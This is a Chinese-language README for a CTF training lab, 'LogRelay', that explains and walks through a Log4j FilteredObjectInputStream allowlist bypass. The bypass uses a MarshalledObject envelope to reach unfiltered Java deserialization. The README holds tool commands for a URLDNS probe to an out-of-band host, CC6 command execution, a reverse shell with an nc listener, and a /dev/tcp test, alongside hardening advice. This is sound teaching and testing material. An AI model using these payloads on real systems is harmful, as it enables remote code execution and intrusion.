# LogRelay CTF

一个从漏洞原理出发重新设计的 Log4j 反序列化靶场（CVE 未分配，对应 Apache
logging-log4j2 issue #4255 的白名单绕过问题）。


## 挑战背景

某日志平台上线了"二进制日志中继站" **LogRelay**：客户端把 Java 日志事件
序列化后，用私有分帧协议 `LG01` 推送到采集端口。平台自认为加了防护——
反序列化时使用了 Log4j 自带的 `FilteredObjectInputStream`（FOIS）白名单。

你的目标：拿到容器里的 `/flag.txt`。

## 环境构成

```text
┌─────────────── Docker: gateway ───────────────┐
│  Java 21 / Log4j 2.24.3 / commons-collections 3.2.1 │
│                                                  │
│  TCP 5514  LG01 分帧采集端口（漏洞面）           │
│  HTTP 8081 GET /health 状态反馈（事件计数等）     │
│  /flag.txt 只读挂载                              │
└──────────────────────────────────────────────────┘
```

- 采集端口：`tcp://0.0.0.0:5514`
- 状态端口：`http://127.0.0.1:8081/health`
- 依赖：Log4j 2.24.3（FOIS + LogEventProxy）+ commons-collections 3.2.1
  （作为"遗留缓存组件"的传递依赖存在，真实业务场景常见）

## LG01 协议（反序列化前置知识）

每个帧：

```text
4 字节魔数 "LG01" | 1 字节版本 0x01 | 4 字节大端长度 N | N 字节负载
```

负载 = 一个 Java 序列化对象流（`AC ED 00 05` 开头）。服务端收到帧后，用
`FilteredObjectInputStream` 读取负载并反序列化为 `LogEvent`。

## 漏洞原理

1. **FOIS 是"只看得到顶层描述符"的白名单**：它只重写了 `resolveClass()`，
   对流里出现的类描述符逐个放行/拦截。
2. **白名单里有一个黑箱类 `java.rmi.MarshalledObject`**：它把内容存在
   不透明的 `byte[] objBytes` 里，FOIS 看不到里面的类；而调用
   `MarshalledObject.get()` 时，它会新建一个**没有任何过滤**的
   `ObjectInputStream` 去反序列化那些字节。
3. **Log4j 自己提供了触发器**：序列化 `LogEvent` 时，日志事件会走
   `LogEventProxy`（writeReplace），其 `marshalledMessage` 字段就是一个
   `MarshalledObject<Message>`；反序列化时 `readResolve() → message()` 自动
   调用 `marshalledMessage.get()`——这一步就是无过滤反序列化。
4. **异常被吞，利用静默**：`message()` 捕获所有异常并回退到 `SimpleMessage`，
   所以哪怕 gadget 结果不是 Message，接收端也照常返回、照常记一条"正常"日志。

因此：**给 FOIS 接收端发一个"LogEventProxy 包着 MarshalledObject、
objBytes 里藏着任意 gadget"的序列化流 = 完全无过滤的 Java 反序列化 =
有 gadget 库就是 RCE（CWE-502）。**

```text
攻击者负载
└─ LogEventProxy                    ← FOIS 放行（log4j 包）
   └─ MarshalledObject              ← FOIS 放行（白名单类）
      └─ objBytes: byte[]           ← FOIS 放行（原语数组，内容不透明）
         └─ 任意 gadget（本靶场给 CC6 / URLDNS）
             反序列化发生在 MarshalledObject.get() 的新流里，无任何过滤
```

## 快速开始（Ubuntu 22.04 + Docker）

```bash
cd logrelay-ctf
chmod +x scripts/*.sh        # Windows 上克隆的仓库需要补执行位（或用 bash scripts/up.sh）
./scripts/up.sh
curl -s http://127.0.0.1:8081/health
# 替换成你自己的 flag 内容（可选）
echo 'flag{...}' > flag.txt.example
```

> 靶场已在本机做过端到端验证（JDK 16 + 官方 log4j 2.24.3 + CC 3.2.1）：
> 裸 URLDNS 被 FOIS 拒绝、信封 URLDNS 被接受、信封 CC6 成功执行命令并落地证明文件。

## 解题（writeup 骨架）

### 第 0 步：侦察

```bash
curl -s http://127.0.0.1:8081/health | python3 -m json.tool
nc -vz 127.0.0.1 5514
```

### 第 1 步：检测（URLDNS，无需 gadget 库）

准备一个 OOB DNS 平台（dnslog.cn / interactsh），然后：

```bash
python3 tools/logrelay.py detect -t 127.0.0.1 -p 5514 --oob YOUR-ID.oast.pro
```

OOB 平台收到 `YOUR-ID...` 的 DNS 查询 = 内层流确实无过滤（绕过成立）。

### 第 2 步：RCE 拿 flag

```bash
# 起一个回连监听
nc -lvnp 4444

python3 tools/logrelay.py rce -t 127.0.0.1 -p 5514 \
    --lhost host.docker.internal --lport 4444
```

说明：`rce` 指定 `--lhost/--lport` 时是**反弹 shell 模式**，工具本身不会
自动监听——`nc -lvnp 4444` 要你自己先在另一个终端开着。`--lhost` 必须是
**靶机容器能连回你机器**的地址：

- 本靶场的 compose 已配置 `host-gateway`，同一台 Docker 主机直接填
  `host.docker.internal`；
- 默认 docker0 网桥的容器才用 `172.17.0.1`；
- 跨主机部署则填你机器的内网 IP。

只想执行命令（不回显）就不带 `--lhost`：

```bash
python3 tools/logrelay.py rce -t 127.0.0.1 -p 5514 -c "touch /tmp/PWNED"
```

## 排错：没收到 shell 先查这三件事

1. **RCE 到底打没打进去**：看 `/health` 计数。

   ```bash
   curl -s http://127.0.0.1:8081/health
   ```

   `accepted` 增加 = 绕过成功且静默处理；`rejected` 增加 = 外层流被拒
   （payload 结构问题）。先用不依赖回调的命令做对照：

   ```bash
   python3 tools/logrelay.py rce -t 127.0.0.1 -p 5514 -c "touch /tmp/PWNED"
   docker compose exec gateway ls -l /tmp/PWNED
   ```

2. **容器到宿主机的地址对不对**：在容器里看默认网关。

   ```bash
   docker compose exec gateway sh -c 'ip route | grep default'
   ```

   这个网关地址才是该网络里能连回宿主机的地址；compose 网络的网关通常
   **不是** `172.17.0.1`。或者直接测连通性：

   ```bash
   docker compose exec gateway bash -c \
     'echo hi > /dev/tcp/host.docker.internal/4444'
   ```

3. **宿主机防火墙**：Ubuntu 的 ufw 默认会拦容器回连，临时放行或关闭：

   ```bash
   sudo ufw allow 4444/tcp
   # 或 sudo ufw disable
   ```

也可以在容器里直接验证 RCE 副作用：

```bash
docker compose exec gateway ls -la /tmp
```

## 如何证明这是 log4j `FilteredObjectInputStream` 漏洞

### 1. 对照组实验（一键）

```bash
python3 tools/proof.py -t 127.0.0.1 -p 5514 \
    --health http://127.0.0.1:8081/health
```

| 实验 | 载荷 | 预期 | 实测 |
|---|---|---|---|
| C1 | 裸 URLDNS（不套信封，顶层即 `java.net.URL`） | `rejected +1` | PASS（`Class is not allowed for deserialization`） |
| C2 | 信封 URLDNS | `accepted +1` | PASS（内层流无过滤） |
| C3 | 信封 CC6（`touch /tmp/PROOF_<pid>`） | `accepted +1` 且命令落地 | PASS |

同一个 gadget 有/无信封结果完全相反：拦截确实由 FOIS 的 `resolveClass`
白名单执行，绕过点是白名单看不见的信封内部。

### 2. 字节级证据：FOIS 只看到三个类

`proof.py` 会解析信封 payload 的外层对象图，打印 FOIS `resolveClass`
实际检查到的类，实测只有：

```text
org.apache.logging.log4j.core.impl.Log4jLogEvent$LogEventProxy
java.rmi.MarshalledObject
[B
```

所有 gadget 类（`TiedMapEntry`、`LazyMap`、`InvokerTransformer`…）只存在于
`objBytes` 的内嵌序列化流里，外层解析根本不会经过它们——这就是
`resolveClass` 型白名单的盲区。

### 3. 关键路径阻断实验

给服务端 JVM 加 `-Djdk.serialFilter=!java.rmi.MarshalledObject` 后，同一
payload 全部变为 `rejected`（`InvalidClassException: filter status:
REJECTED`）→ 证明 `MarshalledObject` 在攻击的必经路径上，且 FOIS 的过滤
机制确实在生效。

把受害端 commons-collections 换成 3.2.2 再打 C3：`accepted` 照旧但命令
不执行（静默）→ 证明绕过与 gadget 版本无关，RCE 依赖的是 gadget 库。

### 4. 源码/字节码核对

- log4j-api 2.24.3 的 `SerializationUtil.class` 字节码确实包含
  `java.rmi.MarshalledObject`（可 `javap -p -c` 核对
  `org.apache.logging.log4j.util.internal.SerializationUtil`）；
- `LogEventProxy` 有 `marshalledMessage` 字段、`readResolve()`、`message()`，
  `message()` 里调用 `marshalledMessage.get()` 并吞掉所有异常；
- 网关日志里的 `processed event ... msg=null` 就是"异常被吞、回退到
  `SimpleMessage`"的运行现场。

### 5. 排除其他漏洞

- **不是 Log4Shell**：不经过日志字符串、不使用 JNDI/LDAP，触发点是反序列化
  代理 `readResolve`；
- **不是纯应用层反序列化漏洞**：接收端只调用
  `FilteredObjectInputStream.readObject()`，从没碰过
  `MarshalledObject.get()`——`get()` 是 Log4j 的 `LogEventProxy` 自动调用的。

### 对照组

把同样的 gadget **不套信封**直接发给采集端口，会被 FOIS 拒绝：

```bash
python3 tools/logrelay.py build --chain detect --oob x.oast.pro -o raw.bin
python3 - <<'PY'
import socket
data = open("raw.bin","rb").read()
s = socket.create_connection(("127.0.0.1", 5514)); s.sendall(data); s.close()
PY
curl -s http://127.0.0.1:8081/health   # rejected 计数 +1
```

`/health` 里的 `accepted/rejected` 计数就是"静默成功"的观察窗口：信封版
payload 会让 `accepted +1`，裸 gadget 会让 `rejected +1`。

## 攻击端工具

`tools/` 全部为纯 Python 3（无需 JVM、无需 ysoserial），分三层：

| 文件 | 作用 |
|---|---|
| `jser.py` | 最小 Java 序列化协议编码器（类描述符/对象/数组/字符串/类） |
| `chains.py` | 内层 gadget：URLDNS（检测）与 CC6（RCE），字节级手写 |
| `envelope.py` | LogEventProxy → MarshalledObject 信封（绕过核心） |
| `logrelay.py` | 命令行入口：build / detect / rce / wrap |
| `proof.py` | 对照组证明脚本（C1/C2/C3 + 字节级类名解析） |

常用命令：

```bash
# 只构造，不发送（可配合 nc/burp 手工投递）
python3 tools/logrelay.py build --chain detect --oob x.oast.pro -o payload.bin
python3 tools/logrelay.py build --chain rce -c "id" -o cc6.bin

# 包装任意 ysoserial 输出（换用别的 gadget 库）
java -jar ysoserial.jar CommonsCollections6 "id" | \
  python3 tools/logrelay.py wrap -t 127.0.0.1 -p 5514 --gadget -
```

## 防御对照（同一个环境里的"加固题"）

在 `docker-compose.yml` 的 `gateway` 服务加一个环境变量即可（Gradle
启动脚本会自动把 `JAVA_OPTS` 传给 JVM）：

```yaml
    environment:
      JAVA_OPTS: "-Djdk.serialFilter=!java.rmi.MarshalledObject"
```

同一 payload 会被拒收，但同时也会拒绝合法的序列化 LogEvent——这正是
"该漏洞没有透明补丁"的体现。结构性解法是把日志传输改成 JSON / RFC 5424，
而不是 Java 序列化。

## 清理

```bash
./scripts/down.sh
```

## 免责声明

仅用于授权环境与 CTF 教学。靶场默认对所有人开放采集端口，请勿暴露到公网。
请勿用于任何未授权环境进行测试
